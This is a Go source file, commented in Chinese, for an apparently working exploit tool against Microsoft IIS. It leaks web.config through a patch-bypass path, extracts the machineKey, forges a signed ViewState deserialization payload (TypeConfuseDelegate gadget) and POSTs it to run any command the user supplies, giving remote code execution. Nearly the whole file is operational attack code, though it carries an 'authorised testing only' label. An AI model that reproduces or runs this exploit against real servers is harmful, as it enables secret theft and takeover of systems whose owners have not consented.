// rce 是完整 EXP：泄露 web.config → 取 machineKey → 取 __VIEWSTATEGENERATOR
// → 纯 Go 伪造 ViewState → POST 提交。仅限授权安全测试。
package main

import (
	"flag"
	"fmt"
	"os"
	"strings"
	"time"

	"NamesIIS-Bypass/internal/bypass"
	"NamesIIS-Bypass/internal/httpkit"
)

const usage = `bypass-rce - IIS NamesIIS 补丁绕过：machineKey → ViewState RCE

ViewState 由纯 Go 生成（github.com/vulncheck-oss/go-exploit），
无需 ysoserial.exe，无需 Windows / .NET 运行时。
默认 legacy 签名模式，与文章的 ysoserial --generator 命令一致。

用法:
  # 全自动（泄露 → 取 generator → 伪造 ViewState → POST）
  # 默认命令即文章命令：cmd /c ping -n 3 127.0.0.1 > C:\Users\Public\pwned.txt
  rce --host HOST --page /vb.aspx

  # 手工提供已获取的凭据
  rce --host HOST --cmd "..." --page /vb.aspx \
      --validation-key KEY --decryption-key KEY --generator GEN \
      --validationalg HMACSHA256 --decryptionalg AES

参数:
  --host              目标：IP / host:port / 完整 URL
  --port              覆盖端口
  --proxy             裸代理 host:port
  --page              匿名 WebForms 页路径（默认 /vb.aspx，用于取 generator 与现代签名）
  --cmd               要执行的系统命令（默认与文章一致：cmd /c ping -n 3 127.0.0.1 > C:\Users\Public\pwned.txt）
  --gadget            ViewState gadget（默认 TypeConfuseDelegate）
  --legacy            用旧版签名（generator 直接参与），对应文章 --generator 模式（默认开启）
  --modern            改用 .NET 4.5 现代加密签名模式（密钥由页面路径派生，非文章场景）
  --validation-key    手工指定 validationKey（跳过泄露）
  --decryption-key    手工指定 decryptionKey（跳过泄露）
  --validationalg    默认 HMACSHA256
  --decryptionalg    默认 AES（当前仅支持 AES）
  --generator         手工指定 __VIEWSTATEGENERATOR（跳过页面提取）
  --no-leak           不自动泄露，强制使用手工参数
  --print-state       只生成并打印 ViewState，不发送
`

func main() {
	flag.Usage = func() { fmt.Fprint(flag.CommandLine.Output(), usage) }
	host := flag.String("host", "", "target")
	port := flag.Int("port", 0, "override port")
	proxy := flag.String("proxy", "", "raw proxy host:port")
	page := flag.String("page", "/vb.aspx", "anonymous WebForms page")
	// 默认命令与文章完全一致（ping 回连写文件，验证命令执行）。
	cmdStr := flag.String("cmd", `cmd /c ping -n 3 127.0.0.1 > C:\Users\Public\pwned.txt`, "command to execute")
	gadget := flag.String("gadget", "TypeConfuseDelegate", "ViewState gadget")
	legacy := flag.Bool("legacy", true, "use legacy ViewState signing (generator-based, default)")
	modern := flag.Bool("modern", false, "use modern .NET 4.5 encrypted ViewState instead")
	validKey := flag.String("validation-key", "", "validationKey")
	decryptKey := flag.String("decryption-key", "", "decryptionKey")
	validAlg := flag.String("validationalg", "HMACSHA256", "validation algorithm")
	decryptAlg := flag.String("decryptionalg", "AES", "decryption algorithm")
	generator := flag.String("generator", "", "__VIEWSTATEGENERATOR")
	noLeak := flag.Bool("no-leak", false, "skip auto leak")
	printState := flag.Bool("print-state", false, "generate and print ViewState only")
	flag.Parse()

	if *host == "" {
		fmt.Fprintln(os.Stderr, "rce: error: the following arguments are required: --host")
		os.Exit(2)
	}
	portArg := -1
	flag.Visit(func(f *flag.Flag) {
		if f.Name == "port" {
			portArg = *port
		}
	})
	t, err := httpkit.ParseTarget(*host, portArg)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	fmt.Fprintf(os.Stderr, "[*] target: %s://%s:%d\n", t.Scheme, t.Host, t.Port)

	var mk bypass.MachineKey
	manual := *validKey != "" && *decryptKey != "" && *generator != ""

	if !manual && !*noLeak {
		fmt.Fprintln(os.Stderr, "[*] 步骤 1/3：泄露 web.config 获取 machineKey")
		resp, err := httpkit.Get(t.Host, t.Port, bypass.LeakPath, *proxy, 30*time.Second,
			[]string{"Accept: */*", "Connection: close"}, t.Scheme, t.HostHeader)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] 泄露请求失败: %s (%s)\n", err, httpkit.ErrorName(err))
			os.Exit(1)
		}
		body := httpkit.Dechunk(resp)
		if !strings.Contains(httpkit.StatusLine(resp), "200") || !bypass.LooksLikeWebConfig(body) {
			fmt.Fprintf(os.Stderr, "[!] 泄露失败: %s（检查补丁状态/静态处理器前提）\n",
				httpkit.StatusLine(resp))
			os.Exit(1)
		}
		mk, err = bypass.ParseMachineKey(body)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] %s\n", err)
			os.Exit(1)
		}
		fmt.Fprintln(os.Stderr, "[+] machineKey 已提取")
	} else {
		mk = bypass.MachineKey{
			ValidationKey: *validKey, DecryptionKey: *decryptKey,
			ValidationAlg: *validAlg, DecryptionAlg: *decryptAlg,
		}
		fmt.Fprintln(os.Stderr, "[*] 使用手工提供的 machineKey")
	}

	gen := *generator
	if gen == "" {
		fmt.Fprintf(os.Stderr, "[*] 步骤 2/3：从 %s 提取 __VIEWSTATEGENERATOR\n", *page)
		resp, err := httpkit.Get(t.Host, t.Port, *page, *proxy, 30*time.Second,
			[]string{"Connection: close"}, t.Scheme, t.HostHeader)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] 取页面失败: %s (%s)\n", err, httpkit.ErrorName(err))
			os.Exit(1)
		}
		gen, err = bypass.ExtractGenerator(httpkit.Dechunk(resp))
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] %s\n", err)
			os.Exit(1)
		}
		fmt.Fprintf(os.Stderr, "[+] generator=%s\n", gen)
	}

	useLegacy := *legacy
	if *modern {
		useLegacy = false
	}

	vg := bypass.ViewStateGen{
		Gadget: *gadget, Command: *cmdStr, Generator: gen,
		MachineKey: mk, PagePath: *page, Legacy: useLegacy,
	}

	fmt.Fprintf(os.Stderr, "[*] 步骤 3/3：纯 Go 生成 ViewState (%s)\n",
		map[bool]string{true: "legacy 签名 / 文章模式", false: "modern 加密签名"}[useLegacy])
	viewState, err := vg.Build()
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] %s\n", err)
		os.Exit(1)
	}
	fmt.Fprintf(os.Stderr, "[*] ViewState 长度: %d (legacy=%v)\n", len(viewState), useLegacy)

	if *printState {
		fmt.Println(viewState)
		return
	}

	body := bypass.BuildPostBody(viewState, gen)
	resp, err := httpkit.Post(t.Host, t.Port, *page, body, *proxy, 30*time.Second,
		bypass.PostHeaders(), t.Scheme, t.HostHeader)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] POST 失败: %s (%s)\n", err, httpkit.ErrorName(err))
		os.Exit(1)
	}
	status := httpkit.StatusLine(resp)
	fmt.Fprintf(os.Stderr, "[*] 响应: %s\n", status)
	// 文章场景：payload 在 gadget 后故意抛错，返回 500 但命令已执行。
	if strings.Contains(status, "500") {
		fmt.Fprintln(os.Stderr, "[+] 500 属预期：gadget 后抛错，命令已执行")
	} else {
		fmt.Fprintln(os.Stderr, "[!] 非 500 响应，与文章成功特征不符，请核对 machineKey/generator/legacy 模式")
	}
	fmt.Fprint(os.Stdout, httpkit.Dechunk(resp))
}
